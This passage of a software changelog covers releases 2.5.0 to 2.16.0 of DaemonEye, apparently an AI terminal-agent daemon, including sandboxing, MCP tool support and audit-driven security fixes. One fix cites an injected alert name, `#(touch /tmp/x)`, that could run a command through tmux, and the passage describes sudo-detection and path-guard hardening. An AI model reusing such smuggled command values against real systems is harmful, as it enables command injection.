  - The startup sweep removes orphaned `de-*` secret scopes.
- **Cloud sandboxes.**
  - A ghost's agent profile, or `[sandbox] script_profile` for scheduled
    scripts, may set `location = "cloud"`.
  - The run gets a `de-cloud-*` sandbox with a mandatory `ttl` and
    `--on-timeout delete`. It needs no local sbx daemon.
  - Each daemon keeps a ledger of the cloud sandboxes it created. It
    sweeps and lists only those, never another machine's.
- **`daemoneye doctor` sbx diagnose row.** It repeats `sbx diagnose`'s
  own verdict and never fails.
- **No dynamic MCP in sandboxes.** Local daemon sandboxes are created
  with `--static-mcp none`.
- **Live contracts.** `DAEMONEYE_SBX_LIVE=1` (`tests/sbx_live.rs`) and
  `DAEMONEYE_SBX_CLOUD_LIVE=1` (`tests/sbx_cloud_live.rs`, bills). Both
  run on demand only.

### Fixed
- **Preflight (#21).** It reads `sbx daemon status --json`, so a running
  sbx daemon is recognised again. A stopped daemon and unreadable output
  now give different reasons. With sandboxes on, a failed preflight at
  startup logs a warning.
- **sbx output drift.** DaemonEye reads v0.54.1/v0.55.0 `create`, `ls`,
  policy-log and signed-out output again. An unreadable policy-log entry
  is reported, never dropped.
- **Pause and resume in sandboxes.** The in-VM signal script is
  dash-safe; pause had never reached the foreground job.
- **Sandbox create** has its own longer bound, so a cold kit pull or
  build no longer times out at 10 s.
- **The hint for a stopped sbx daemon** says
  `sbx daemon start --detach`.

### Removed
- **The docker-era `[sandbox]` keys**: `runtime`, `image`,
  `proxy_image`, `workdir`, `run_as`, `docker_host`, `limits.pids`,
  `limits.scratch` and `[sandbox.ghost_defaults]`. A config holding one
  refuses to load and names each key to delete.

### Known limits
- **Local custom secrets on sbx v0.55.0.** A local sandbox's service
  receives the placeholder, not the value. Nothing leaks, but the request goes unauthenticated. Cloud
  sandboxes inject the value. Run work that needs a secret on a cloud
  profile.

## [2.16.0] — 2026-12-02 — M44 MCP client

DaemonEye now uses MCP servers as tools: local servers over stdio and
remote ones over Streamable HTTP. Their tools go through the same
approval gate, masking and budgets as DaemonEye's own. The reference
server is rexyMCP (`rexymcp serve`). The retrospective is in
`docs/dev/milestones/M44-mcp-client/README.md`.

### Added
- **`[mcp.servers.<name>]` config.**
  - **stdio** (`command`, `args`, `env`, `env_passthrough`, `cwd`): the
    server starts with a cleared environment, so the daemon's API keys
    never reach it unasked.
  - **http** (`url`, static `headers`, `bearer_token_env` read at
    connect time): no secret is stored in `config.toml`, and reserved
    headers are refused by name.
  - **Every entry** can also set `roots`, `enabled`, `always_load`,
    `auto_approve` and `timeout_secs` (1–3600, default 120).
  - A bad entry is logged and skipped; it never stops the daemon.
- **Supervised servers.**
  - Each enabled server starts with the daemon. It reconnects with
    backoff (1 s doubling to 30 s) when it exits or its connection
    drops.
  - `daemoneye reload` starts added servers, stops removed ones and
    restarts changed ones.
  - Shutdown ends every server and leaves no orphan process.
- **`daemoneye mcp list`.** Shows each server's state, transport and
  tools.
- **`daemoneye doctor`** has an `mcp` row. It warns on an invalid entry,
  a stdio command not on `PATH`, or an unset `bearer_token_env`.
- **MCP tools in the model's tool set.**
  - Each server is the deferred group `mcp:<name>`, pulled in by
    `load_tools`, or sent on every request with `always_load`.
  - Its tools are named `mcp__<name>__<tool>`. Names that would collide
    or run past 64 characters are refused and logged, never merged.
  - All three providers render them from the tool's own schema.
- **The approval panel for MCP calls.** It shows the server, the tool,
  the server's hints (shown, never trusted) and the masked arguments.
  - **Y** runs the call; **A** approves this tool for the session;
    **N** denies it; a typed message redirects the turn.
  - `auto_approve` skips the panel, and `ask --raw` denies it.
- **Ghost Shells and MCP.** A ghost sees and calls an MCP tool only when
  its agent's tool policy explicitly allows it by name. Ghosts never
  prompt.
- **Bounds on every call.**
  - **Timeouts.** Each call has the entry's timeout. A call past it is
    cancelled on the server (`notifications/cancelled`), and so is a
    call whose turn or ghost run is cancelled.
  - **Results** are masked and cut to 256 KiB.
  - **Events.** Each call writes one `mcp_call` event, without its
    arguments or result.
- **Masking.** The userinfo of an `http(s)` URL
  (`https://user:secret@host`) is masked as `<URL_CREDENTIALS>`.

### Fixed
- **`cancel_schedule` / `delete_schedule` in chat.** The approval panel
  for these two tools was never shown, so every call timed out as a
  denial. Fixed in M44 phase 06b.

### Internal
- **Layering gate.** `tests/layering.rs` has a layer for the new `mcp`
  module (domain, L4). It resolves crate-root aliases and fails on any
  reference to an unlayered module (audit row A10). Its allowlist stays
  empty.
- **Dependencies.** `rmcp` 3.12, with client features only. A dev-only
  `rmcp` with server features runs the test fixtures: one test binary
  re-execs itself as a stdio server and serves the same fixture
  in-process over HTTP.

### Notes
- **rexyMCP.** rexyMCP 0.9.1 checks a `repo_path` against
  `CLAUDE_PROJECT_DIR`, not `roots/list`. Set it in the server's `env`
  (see the README example).

## [2.15.0] — 2026-12-01 — M43 Architecture & debt

This release pays down the structural debt that the 2.10.0 audit named, wherever
there was a real seam to cut along. Most of it is internal: the module graph
now has layers, and a test holds them. Daemon code reaches shared state through
`DaemonState`, and ghost runs start through one spawner. The executor reaches
its client through a `ToolClient` seam instead of raw socket halves. The
retrospective and the audit ledger are in
`docs/dev/milestones/M43-architecture/README.md` and
`docs/design/daemoneye_audit_ledger.md`.

> **Wire protocol.** The client and daemon now carry an IPC protocol
> version (`PROTOCOL_VERSION = 1`) on `Ask`, `ChatAttach` and the status
> report.
> - A request whose protocol is neither `0` nor the daemon's own is
>   refused at ingress. The refusal names both versions and says to
>   restart. `0` covers pre-versioning clients, and they are still
>   accepted.
> - `daemoneye status` prints the daemon's version and protocol, and
>   flags a mismatch.
> - Dead and one-sided messages are removed: the schedule, script and
>   runbook list frames, `ScheduleRemoveResponse`,
>   `ResetSessionToolCount`, and the ignored `Ask.model`. A 2.14 client's
>   `Ask` still parses.

**Changes**
- **`daemoneye run resume`** with a bad run id answers with one error and
  exits non-zero, where it printed a system message and exited 0.
- **Memory index:** a rebuild finds the agent memory namespaces by
  listing `agents/*/memory/`, so an agent folder with no valid
  `config.toml` still has its memories indexed.
- **Dependencies:** the direct `nix` dependency is gone. The instance
  lock uses `File::try_lock`, and `geteuid` is one wrapped call in
  `util`.

**Fixes**
- **Ghost lifecycle:** every spawn path publishes all four lifecycle
  notices (Started, Completed, Failed and Skipped): the webhook, a
  scheduled job, a resume, and `spawn_ghost_shell` from a chat or a
  ghost. A resume whose reply fails to send no longer leaks its
  concurrency slot.
- **Masking:** the default masking patterns are installed under one write
  lock, which fixes a race in the test suite.

**Internal**
- **Module layers:** `tests/layering.rs` holds the layer table, and its
  allowlist went from 29 back edges to none. The moves keep every old
  path working through a re-export or alias:
  - `events`, `paths`, `metrics` and `instance` are new top-level
    modules;
  - the pure `sbx` helpers moved to `shell::sbx`;
  - the epoch store moved to `memory::epochs`;
  - the spend ledger moved to `cost::spend`;
  - `webhook` moved under `daemon`.
- **`DaemonState`** owns the shell registry, the bus, the alert registry,
  the presence registry, the run registry, the spend ledger and the
  sandboxes. Each field has a test that two instances do not share.
- **`PendingCall`** carries `id` and `thought_signature` once, and wraps
  a `CallKind` with six family sub-enums that are matched exhaustively.
- **Removed dead code:** the tmux-era pane classifier and `search_dir`.

## [2.14.0] — 2026-11-29 — M42 Performance & concurrency

This release stops the daemon's async runtime from doing blocking work, and
removes the daemon's observation of tmux. The 2.10.0 audit's performance
rows are all triaged. Each change came with a test that failed on the old
code. The retrospective, live check and audit ledger are in
`docs/dev/milestones/M42-performance/README.md` and
`docs/design/daemoneye_audit_ledger.md`.

> **Behaviour change — the daemon no longer observes tmux.** Commands
> already ran in daemon-owned PTY shells; now the daemon starts no `tmux`
> subprocess at all, where 2.13.0 polled tmux every 2 s. tmux is only the
> terminal a chat client may run in, and the client's calls live in
> `src/cli/tmux_client.rs`.
> - **Removed:** the target pane (`/pane`, `/panes`, the startup pane
>   prompt), the `[PANE MAP]` and `[OTHER SESSIONS]` prompt blocks, the
>   alert overlay, the remote-host prompt line and
>   `daemoneye schedule windows`.
> - **Ignored with a warning:** `[daemon] tmux_session` and
>   `daemon --session`.
> - **`get_shell_context`** takes no parameters. It lists the daemon's
>   own shells only.
> - **Wire protocol:** `PaneSelectPrompt`/`PaneSelectResponse`, `SetPane`
>   and `ListPanesForSession` are removed, along with `Ask`'s pane and
>   tmux-session fields. A 2.14 daemon ignores a 2.13 client's extra
>   `Ask` fields, but answers its `/pane` and `/panes` requests with an
>   error. Upgrade the client and the daemon together.

> **Behaviour change — the hostname is read once per process.** A host
> renamed while the daemon runs is picked up at the next restart.

**Performance**
- **SQLite:** the memory index runs in WAL mode with `synchronous=NORMAL`
  and a 5 s busy timeout, so two concurrent writers both land. A failed
  reconcile can be retried.
- **Event log:** `log_event`'s index writes go through one background
  writer instead of blocking a worker. The archive takes its offset from
  the write itself.
- **Locks:** `Bus::publish` no longer holds its locks across inline sink
  I/O. The daemon's lock order is written in `docs/architecture.md` § 1.2
  and held by a test. The catch-up brief, webhook dedup and the shell
  registry release their locks before disk I/O.
- **Reads that seek:**
  - `read_line_at_offset` seeks instead of scanning from byte 0.
  - `read_shell_log` reads only the tail of a large cast.
  - `scrollback_rows(n)` visits only the `n` rows it returns.
- **Off the workers:** these now run on the blocking pool:
  - prompt assembly, `handle_refresh` and the ghost prompt;
  - `handle_status` and the shell list, each shell's index loaded once;
  - `read_memory`, `search_repository` and `recall_context`.

  A host-context cache hit takes only the read lock.
- **Sandboxes:** the program-notices tick reads a sandbox shell's program
  status locally, without an `sbx exec` every 2 s.
- **Hot loops:**
  - `turns_map` and `events_map` have indexes for their deletes.
  - The Gemini first-token check short-circuits.
  - Clean text skips the per-pattern masking scans through a `RegexSet`
    pre-filter. Text that matches is masked exactly as before.
  - `SseBuffer` reads through a cursor instead of shifting its buffer for
    every line.
  - `persist_final_turn_history` clones the history only when it
    compacts.

**Fixes**
- **Interrupt grace:** a command that traps SIGINT and exits just after
  the grace sees the shell `Idle` now keeps its real exit code. A 500 ms
  drain still reads an end marker already on its way.
- **File edits:** `edit_file`'s `edit`, `copy` and `delete` refuse a
  non-regular file, or one over the read cap, as `read_file` does.
- **Presence:** a chat client's presence push queue is bounded at 256
  frames. A client that stops reading drops its pushes instead of
  growing the daemon's memory.

## [2.13.0] — 2026-11-28 — M41 Correctness & reliability

This release fixes the 2.10.0 audit's remaining correctness rows, starting
with the test suite and the source gates. It also closes GitHub issues #4,
#11, #12, #13, #15, #16, #17 and #18. Each fix came with a test that failed
first. The retrospective, live check and audit ledger are in
`docs/dev/milestones/M41-correctness/README.md` and
`docs/design/daemoneye_audit_ledger.md`.

> **New — cron schedules can run in a time zone (issue #4).**
> `schedule_command` takes an optional IANA `tz` for a cron job, such as
> `America/Los_Angeles`.
> - The cron is evaluated in that zone and fired in UTC, so a 05:00 job
>   stays at 05:00 local across DST.
> - A DST gap is skipped. A repeated wall time fires once, at the earlier
>   instant.
> - An unknown zone is refused at creation.
> - `list_schedules` shows the next run in UTC and in the job's zone.
> - A job without `tz` still runs in UTC, and old `schedules.json` files
>   load unchanged.

> **Behaviour change — provider retries follow one rule.** The HTTP
> status path and the in-stream error path now share one classifier:
> - 408, 429, 5xx and the providers' transient error codes are retried.
> - Quota, billing and spend errors are never retried, even on a 429.
> - An `x-should-retry` header decides when it is present.
>
> The circuit breaker:
> - is per provider;
> - records success only when a stream finishes;
> - is not tripped by a 4xx;
> - lets exactly one probe through when half-open.

> **Behaviour change — an interval of 0 is refused.** `ScheduleStore`
> refuses a zero interval when a job is added. A zero interval already in
> `schedules.json` is marked `Failed` at load, instead of hanging the
> store.

**Fixes**
- **Tests and gates:**
  - Environment-mutating tests hold the home guard across their awaits.
  - Test cleanup restores `$SHELL`, `$TMUX` and `$TMUX_PANE` to their
    previous values instead of removing them.
  - `tests/lock_invariant.rs` and `tests/tmux_read_only.rs` parse the
    `syn` AST, so they see production code below a `#[cfg(test)]` item.
  - The lock gate covers `read`, `write` and `try_*`.
- **AI streams:**
  - Transport errors, stalls and provider errors are classified apart.
  - A Gemini malformed call is reported once.
  - An `"error": null` frame is not an error.
- **Redirects:** typing a message at an approval prompt keeps the results
  of tools that already ran in that batch. The calls that did not run get
  a not-run result.
- **Sessions:**
  - A loaded session is cut at a clean turn start, so it never opens on
    an orphan tool result.
  - `save_session` keeps `tags` and `parent`.
  - `rename_session` reports a failed `meta.toml` write.
- **Compaction and recall:**
  - Background compaction's first epoch starts at the session start and
    uses the session's model window.
  - Chapter blocks print turn numbers.
  - The recall stemming fallback returns an excerpt, and excerpts clamp
    on char boundaries.
- **Webhook (issue #16):**
  - Dedup keys on fingerprint and status, so a fast `resolved` is
    delivered.
  - A used-up listener is not restarted.
- **Scheduler:**
  - A cancelled job stays cancelled.
  - `save` is serialized, uses a unique synced temp file, and logs its
    errors.
- **Resources:**
  - A turn's inbox is found after a cold reload and released on every
    exit path.
  - A shell whose start fails is closed.
  - The chat sandbox reaper re-checks use under a lock.
  - A ghost's concurrency slot is reserved at the capacity check.
- **Terminal input and TUI:**
  - SGR mouse math is checked.
  - Bracketed paste keeps `[`.
  - OSC 7501 accepts unpadded base64.
  - Wrapped lines and the input line wrap by display width.
  - `/clear` and `/new` reset the status bar, transcript and presence.
  - `top` restores the terminal on panic.
- **Interrupt grace:** a timed-out command stopped by Ctrl-C returns as
  soon as the shell is back at its prompt, not after the full 5 s grace.
- **Notices (issue #13):** a shell created after the daemon started
  reports a `blocked`, `done` or `error` state it already holds at its
  first probe.
- **Labels:**
  - The status bar's model, vendor glyph and context window follow
    `/model` (issue #15).
  - The approval panel names a remote host by its `[hosts.<name>]` key,
    not its ssh address (issue #11).
- **Host context (issue #12):**
  - Each chat session's first prompt collects a fresh host context.
  - Other reads re-collect it after 30 s.
  - The block states when it was captured.
- **Smaller fixes:**
  - Daily spend bounds are DST-safe.
  - Expired memories are not indexed.
  - Command counters survive ring eviction.
  - `gpt-5`, `gpt-4.1` and `o1`/`o3`/`o4` models get their real context
    windows.
  - Log rotation keeps a `daemon.log` in place at every step.
  - `pane_prefs.json` is written atomically.
- **Tooling:**
  - `sandbox status` accepts `sbx version v0.54.0 <sha>` (issue #17).
  - `audit-prompts` counts files that exist under the runtime root, and
    placeholder names like `sN` and `YYYYMMDD`, as current (issue #18).
    Arguments in a path span are no longer read as part of the path.

## [2.12.0] — 2026-11-27 — M40 Security hardening

This release closes the rest of the 2.10.0 audit's security rows. Each fix
came with a test that failed first. S17 was rejected: Rust's runtime
already reopens a closed fd 0–2 before `main`. The retrospective, live check
and audit ledger are in
`docs/dev/milestones/M40-security-hardening/README.md` and
`docs/design/daemoneye_audit_ledger.md`.

> **Behaviour change — three more tools ask first.**
> - `spawn_ghost_shell` from chat now shows an approval prompt.
> - So do `cancel_schedule` and `delete_schedule`, and a ghost may not
>   call either.
>
> All three joined the approval-gated list, so like the other
> approval-gated tools, they are exempt from the per-turn, per-session and
> per-tool budget caps.

> **Behaviour change — names that become paths are validated.** The
> following must be 1–128 characters from `[A-Za-z0-9_-]`:
> - memory namespaces;
> - session ids;
> - prompt names;
> - the names given to `SaveSession` / `LoadSession`.
>
> A named session saved under a name with a `.` or a space can no longer
> be loaded by that name.

**Security**
- **Bounded socket reads:**
  - A request line to the daemon socket is refused at 1 MiB, and a shell
    host frame at 16 MiB. Both caps are checked before the line is
    allocated.
  - So are the approval, credential and prompt replies, and the presence,
    notice and tail streams.
  - Both accept loops take a connection permit before `accept`.
- **Provider API keys stay in the daemon.** `ANTHROPIC_API_KEY`,
  `OPENAI_API_KEY` and `GEMINI_API_KEY` are removed from the environment
  of:
  - PTY shells;
  - shell hosts;
  - `command` notification routes.
- **File edits:**
  - A remote `edit_file` writes through an `O_EXCL`, mode 0600 temp file
    that its payload creates, so a symlink planted at the temp name is
    never followed.
  - A local edit uses `create_new`, mode 0600 and a random suffix.
- **Path guard:** the guard resolves the deepest existing ancestor and
  checks the canonical path, which closes two holes:
  - `read_file` of a symlink into `~/.ssh/` is refused;
  - an edit through a missing path under a symlink to `~/.daemoneye/` is
    refused.
- **Ghost delegation:** `spawn_ghost_shell` from a ghost narrows the
  child to the caller's:
  - hosts, including a call with no `host`;
  - pre-approved scripts;
  - flags;
  - tool policy.

  Disjoint host lists refuse the spawn.
- **Argument injection:**
  - A host name starting with `-` is refused.
  - ssh argv puts `--` before the destination.
  - Remote `grep` takes its pattern with `-e`.
  - `infocmp` takes `--`.
- **Webhook:**
  - Authentication and the rate limit run before the body is read.
  - The Bearer compare is constant-time.
  - Bodies are capped at 2 MiB.
  - A `reload` rotates the secret.
  - One POST enqueues at most 100 alerts.
  - The analysis rate-limit map evicts.
  - Alert text reaches watchdog, ghost and chat prompts inside an
    untrusted-data block.
- **Masking:**
  - The JSON secret rule keeps the key: `{"password": "<REDACTED>"}`, not
    `{"$1": …}`.
  - A sudo credential stays in zeroizing memory end to end.
  - Secret-bearing types redact in `Debug`.
- **Prompt replies:** a reply whose id is not the open prompt's is a
  denial at every approve/deny prompt. A credential reply for another
  prompt is never typed.
- **fd hygiene:**
  - The readiness pipe is close-on-exec.
  - The passwd lookup for the approval panel's `user@host` label retries
    with a larger buffer only on `ERANGE`.

**Fixes**
- **Long lines typed into a fresh PTY shell are no longer cut short.**
  Before, a line over 4095 bytes written before the line editor went raw
  was truncated. Input now waits for the line editor.

## [2.11.0] — 2026-11-25 — M39 Critical fixes

This release fixes the 2.10.0 audit's P0 rows: the exploitable holes and
broken core flows. Each fix came with a test that failed first. The
retrospective, live check and audit ledger are in
`docs/dev/milestones/M39-critical-fixes/README.md` and
`docs/design/daemoneye_audit_ledger.md`.

> **Action required — re-run `install-sudoers`.** Run
> `daemoneye install-sudoers <script>` again for every script you have
> installed. The NOPASSWD rule now names a root-owned copy at
> `/usr/local/libexec/daemoneye/<euid>/<name>`, not the user-writable
> script. sudo also skipped rule files with a dot in their name, so a
> rule for any `.sh` / `.py` script was never read before 2.11.0. Re-run
> it after every edit to a script too. `daemoneye doctor` warns when a
> copy has drifted from its source.

> **Behaviour change — sudo detection fails closed.** A command word that
> cannot be resolved (`$VAR`, a glob or a brace expansion) now counts as
> elevation. Such commands now get the sudo approval path, and a ghost's
> policy treats them as sudo.

**Security**
- **Webhook text is inert in tmux.** The chat-pane overlay escapes `#`
  and `%`, strips control characters and passes `--`. An alert named
  `#(touch /tmp/x)` can no longer run a command through tmux.
- **Ghost shells:**
  - `open_shell` from a ghost goes through the same sandbox and startup
    gates as a command.
  - Every shell tool records ghost-opened shells as the ghost's, so the
    ghost's teardown closes them.
- **`send_input`:**
  - It refuses a shell id that does not parse, or one the daemon does not
    hold, before any prompt.
  - Input to a remote shell takes that host's per-host grant.
  - `sudo` spelled across a newline or through single-character keys
    reaches the sudo check.
- **Sudoers:**
  - A ghost may run only the exact root-owned copy under sudo, so
    rewriting the script no longer reuses the rule.
  - A ghost running a stale copy publishes a `Warning` notice.
  - `write_script` notes that the sudo version is unchanged until you
    re-install it.
- **Sudo detection** sees through quoting, backslashes, leading
  redirections, the other elevators (`doas`, `pkexec`, `run0`, …) and the
  wrapper commands.
- **Removed:** `GhostPolicy::wrap_remote`, dead code that the audit
  flagged.

**Fixes**
- **Multi-turn ghost runs work on all three providers.** A turn with
  tool calls is stored as the providers expect.
- **Ghost runs report model errors.** A model error, or a stream that
  ends early, now ends the run `Failed` with the provider's error, not
  `Completed`.
- **Command output is capped at 16 MiB.** A command that never stops
  printing is cut from the middle, with a note saying how many bytes
  were dropped. The deadline and the Ctrl-C still fire.
- **The shell host parses every pipelined frame from its own offset**
  (hardening). `host_sends_lagged_when_subscriber_falls_behind` no longer
  flakes.
- **Cost accounting on Anthropic.** It no longer subtracts cached tokens
  from `input_tokens`, which are already uncached, so cached turns stop
  under-reporting.
- **No more panics:**
  - the transcript viewer on a whitespace-only line, or a wide character
    at width 1;
  - an empty `[models]` table, which is now a config error that names it;
  - three byte slices that could cut a UTF-8 character.
- **A webhook ghost reads the live config.**
  - A model added by `daemoneye reload` now reaches it. Before, it ran on
    the startup config.
  - A runbook or agent naming an unconfigured model logs a warning and
    falls back to `default`.
  - The log names the model actually used.

## [2.10.0] — 2026-11-18 — M38 The notice bus

Every subsystem that tells someone something now publishes one `Notice`
onto one in-process bus. This covers webhook alerts and analyses,
scheduler results, the watchdog, ghost runs, background completions and
OSC 7501 terminal reports. Each consumer chooses what it takes by
filtering on the notice's fields. The retrospective and the live check
are in `docs/dev/milestones/M38-notice-bus/README.md`.

> **Breaking — migrate your config before upgrading.** `[webhook]
> severity_threshold` and `[notifications] on_alert` are removed. A
> config that still sets either refuses to start (and to `reload`), and
> the error prints the equivalent `[[notifications.route]]` tables.
> `on_alert` becomes two `command` routes: one for `scheduler` and
> `watchdog`, and one for `webhook` at `min_severity = "warning"`.

- **One notice, common fields** — `id`, `ts`, a five-level `severity`
  (`debug` … `critical`), `source`, `name`, `status`, `fingerprint`,
  `session`, `title`, `body` and `labels`. Masked once at publish, and
  journalled in the event log as `event: "notice"` before any delivery.
- **Routes** — `[[notifications.route]]` sends notices to a sink
  (`history`, `chat_notice`, `alert_registry`, `analyze` or `command`),
  filtered on severity, source, name and status. The default routes
  (`[notifications] default_routes = true`) reproduce 2.9.0's delivery.
  Routes are read per delivery, so `daemoneye reload` applies them.
- **Command sink** — runs a shell command with `$DAEMONEYE_JOB`,
  `$DAEMONEYE_MSG`, `$DAEMONEYE_SEVERITY` and `$DAEMONEYE_SOURCE` set.
- **Terminal notices** — a program reporting `blocked`, `error` or `done`
  over OSC 7501 in a daemon shell publishes a `shell` notice. The default
  routes send it only to the journal.
- **Readers from the journal** — the catch-up brief and the away digest
  read notices by field, not by text prefix. The alert registry rebuilds
  from the last six hours of journal on daemon start, so active alerts
  survive a restart.
- **Ghost trigger** — `auto_analyze`'s watchdog-to-ghost path is a queued
  bus consumer behind the routable `analyze` sink.
- **`daemoneye notices`** — lists past notices from the journal (filters
  `--min-severity`, `--source`, `--name`, `--limit`). `--follow` then
  streams live ones over the new `Request::Subscribe`.
- **Fixes** — a daemon whose config sets a removed key refuses to start,
  and prints the migration on the terminal instead of falling back to
  the defaults. The daemon readiness pipe keeps multi-line errors intact.
  `cargo test` no longer writes into the real `~/.daemoneye` event log
  (issue #10).

## [2.9.0] — 2026-11-16 — M37 Alerts out of history, onto the status bar and `top`

Fixes GitHub issue #3. A webhook alert below `[webhook] severity_threshold`
no longer enters any chat session's history; every firing alert shows on
the chat status bar and in a `top` Alerts panel instead, and the status bar
is redesigned to say the most important things in the fewest columns. The
retrospective and the live check are in
`docs/dev/milestones/M37-alerts-status-bar/README.md`.

- **Alerts out of history** — an alert below the threshold goes to the
  event log and to a daemon-wide registry of active alerts, never to a
  session. An at-threshold alert is delivered as before and also leads the
  status bar in its severity colour. A resolve clears it from the bar and
  from `top` after a ten-second `🧯 resolved <name>` flash.
- **Status bar redesign** — glyph-led, with a word beside every glyph when
  there is room (`💤 idle · 🌓 ctx 20% 📈 +1.3k · 💰 $0.01 💸 $0.0/h ·
  🔄 turn 2 🐢 21 tok/s · ⏳ 1 bg 🐚 1 shell · 🦙 model GLM-5.3    🔒 grants 4`).
  Narrow bars drop the grants detail, the velocities and the alert name
  first, then every word at once. Zero-valued counters are absent. Three
  dialects via `[chat] glyphs = "emoji" | "symbols" | "ascii"`, read at
  chat start; `ascii` is forced on a non-UTF-8 locale. Unknown pricing shows
  as a `?` currency sign. The state glyph runs `💤 idle` → `🧠 thinking` →
  `✋ approve?` → `📡 reconnecting` → `💀 daemon down`.
- **Session counters** — the daemon pushes each session's shell, background
  and ghost counts once a second; a `wait: false` command counts under ⏳
  until its outcome lands.
- **`top` Alerts panel** — every active alert with severity, name and age,
  also in `top --once`.
- **Away digest** — the first chat to attach after a gap gets one digest of
  the script runs per job and the alerts fired per name while nobody was
  attached.
- **Approval panel** — titled `user@host:sN` with the shell the command
  will run in, picked before the prompt and pinned to the run;
  `daemon · runs silently` for `wait: false`. The chat input box has the
  history panel's red border and rounded corners. The panel's own deadline
  now sits five seconds inside the daemon's 60 s wait, so an unanswered
  prompt ends as `⏱ approval timed out` instead of a `Broken pipe` and a
  false `💀 daemon down`.
- **Presence** — a reconnect that fails five times announces `daemon down`
  once and the bar reads `💀 daemon down` for the rest of the outage.
- **Scheduler** — a recurring job left `Running` by a restart skips to its
  next slot, and a failed recurring run no longer ends the job.
- **Hosts and shells** — a `[hosts.*]` entry that names the daemon's own
  machine is warned about at startup and refused by every host-taking tool.
  Any chat session can close an adopted shell; the maintenance tick sweeps
  the files dead shell hosts leave behind.
- **Pricing** — a user-set `*_cost_per_mtok` rate applies to ollama and
  lmstudio models.

## [2.8.0] — 2026-11-12 — M36 Chat UX and audit fixes

The four chat and `top` improvements from `docs/design/2.7.0-UX-improvements.md`
land. Every `critical` and `major` row of the 2026-11-01 codebase audit
(`docs/dev/milestones/M36-ux-and-audit/FINDINGS.md`) is fixed with a test.
The retrospective is in `docs/dev/milestones/M36-ux-and-audit/README.md`.

- **Multi-line paste** — a paste into the input box arrives line for line,
  with no border characters. CR and CRLF line ends become LF.
- **`/approvals` covers every prompt kind** — commands, sudo, scripts,
  runbooks, files, schedules, agents, deletes and per-host grants, each
  `on|off`, plus `all on|off`. The list also names the kinds that are
  always asked. Changes last for the chat session.
- **Status bar** — `turn · context · model · session · up`, in readable
  gray. Context turns amber at 75 % and red at 90 %.
- **`top` attach** — Enter on a Shells row opens a live, read-only view
  of that shell's screen; `q` returns. Exited shells are no longer listed.
- **Approval prompt fixes** — on an 80-column pane the panel shows every
  character of the command, wrapped by display width, with control
  characters visible. `y` / `n` / `a` take effect on Enter, and anything
  longer is a redirect, so typing `abort` denies the call. A pasted
  credential is the credential and never leaks into the next input.
- **Shell reclamation** — a chat's shells close 60 s after its client goes
  away (`[shells] detach_close_secs`), and `list_shells` drops them at
  once. `read_shell` still reads their recordings. A restart re-adopts a
  surviving shell under its owner, and idle adopted shells are reaped.
- **Ghost sudo tightens** — a sudo-bearing ghost command auto-approves
  only as `[sudo] <approved script> [args]`, with sudo detected at any
  command position.
- **The daemon maintains its own `config.toml`** — `read_file` reads it
  with secrets masked. `edit_file` edits it after an always-asked,
  masked prompt; a result that does not parse is refused. `daemoneye
  reload` swaps the runtime sections and names the keys that wait for a
  restart. A seeded `config-reference` memory documents every key.
- **OSC 7501 program status** — the daemon's shells parse program status
  reports into `list_shells`, `read_shell_screen`, `watch_shell` and `top`.
  The chat client reports `working` / `blocked` / `idle` to its own
  terminal.
- **`daemoneye ask` with no daemon** leaves the tty in cooked mode.
- **Background completions** that land during a turn are kept in the
  session's history.
- **Dependencies** — `cargo update`, plus `base64` 0.23 and `rusqlite`
  0.42.

## [2.7.0] — 2026-11-01 — M35 Findings closeout

Every finding carried from M29, M31 and M32 is fixed with a test or closed
with a reason, and the two defects behind GitHub issue #1 are fixed. The
retrospective is in `docs/dev/milestones/M35-findings-closeout/README.md`.

- **A command ending in a heredoc terminator completes** (issue #1) — the
  PTY wrapper runs the command in a brace group, so `python3 - <<'EOF' …
  EOF`, or a last line ending in a `# comment`, no longer swallows the exit
  marker and hangs the shell with every later command typed into it.
- **A long foreground command keeps its turn** (issue #1) — the daemon
  sends keep-alives while a `run_terminal_command` runs, so a command past
  120 s no longer trips the chat client's silence budget. If a client is
  gone when a tool call fails, the turn is persisted with a result for every
  call (`chat --resume` sends a valid history), a warning is logged and the
  run log records why it ended, where before the turn vanished without a
  trace.
- **Text typed during a turn is kept** (M32 #18) — a line typed while a
  turn streams, the greeting turn included, is sent as the next message if
  Enter was pressed, otherwise it pre-fills the input line.
- **`wait: false` records carry the real exit code** (M29 O5) — the
  completion record has the command's exit code, not the launch's `0`, and
  a denial's `mode` matches the call.
- **Status bar after a resume** (M29 O6) — `chat --resume` shows the resumed
  turn number, and the session name stays visible under an approval panel.
- **Remote `copy`** (M31 #36, #37, #40) — builds its shell after approval,
  one dest-exists rule and message for both branches, a per-invocation temp
  path in the destination's own directory.
- **One host prologue** (M31 #78, #79; M32 #13) — `read_file`, `open_shell`
  and the foreground arm share one host-parse and ghost-refusal step;
  `read_file`'s connect failure sends no extra `ToolResult`.
- **Small tidies** (M31 #75; M32 #8) — session-less asks share the named
  owner `ask` through one `chat_owner` helper; one output-header format.
  M32 #3, #9 and #14 are closed as rejected with their reasons.

The suite went from 2618 to 2637 tests.

## [2.6.0] — 2026-10-31 — M33 Dependency refresh

Every dependency is at its latest stable release (`libc` stays on 0.2:
its only newer release is a pre-release). `cargo install --path .`
without `--locked` builds with no warning; under 2.5.0 it warned since
tokio 1.54. The retrospective is in
`docs/dev/milestones/M33-dependency-refresh/README.md`.

- **tokio 1.54 and 11 compatible crates** — clap, reqwest, serde_json,
  similar, toml, uuid and the rest at their latest. The duplicate
  `[dev-dependencies]` entries for serde, serde_json, toml and uuid are
  gone.
- **The chat's terminal reader registers safely** — `AsyncStdin` owns its
  `/dev/tty` file and registers it with `AsyncFd::register`, which tokio
  1.54 requires in place of the deprecated `AsyncFd::new`. That is the one
  `unsafe` block, with its safety argument, and the hand-written `libc`
  open, read and close are gone.
- **rusqlite 0.41 and syn 3** — no code change; the memory index and the
  hygiene gate pass unchanged.
- **vt100 0.18, and a resized shell keeps its screen** — a PTY shell's
  screen is resized in place instead of rebuilt blank. Shrinking pushes
  rows off the top into scrollback, and growing pulls them back, so
  `/attach` and `read_shell_screen` show the earlier output after a
  resize. The `/tail` and `/attach` viewer behaves the same way.
  Lines are not reflowed on a width change, as before.

The suite went from 2615 to 2618 tests.

## [2.5.0] — 2026-10-30 — M32 Findings fixes

What the M31 audit found is fixed or retired. Every defect fix landed
with a test that failed on the 2.4.0 tree first; every tidy changed no
behaviour, held by the suite count. The retrospective is in
`docs/dev/milestones/M32-findings-fixes/README.md`.

- **Unknown session ids are refused** — `/session load` and
  `chat --resume` of an id nothing was saved under reply `unknown
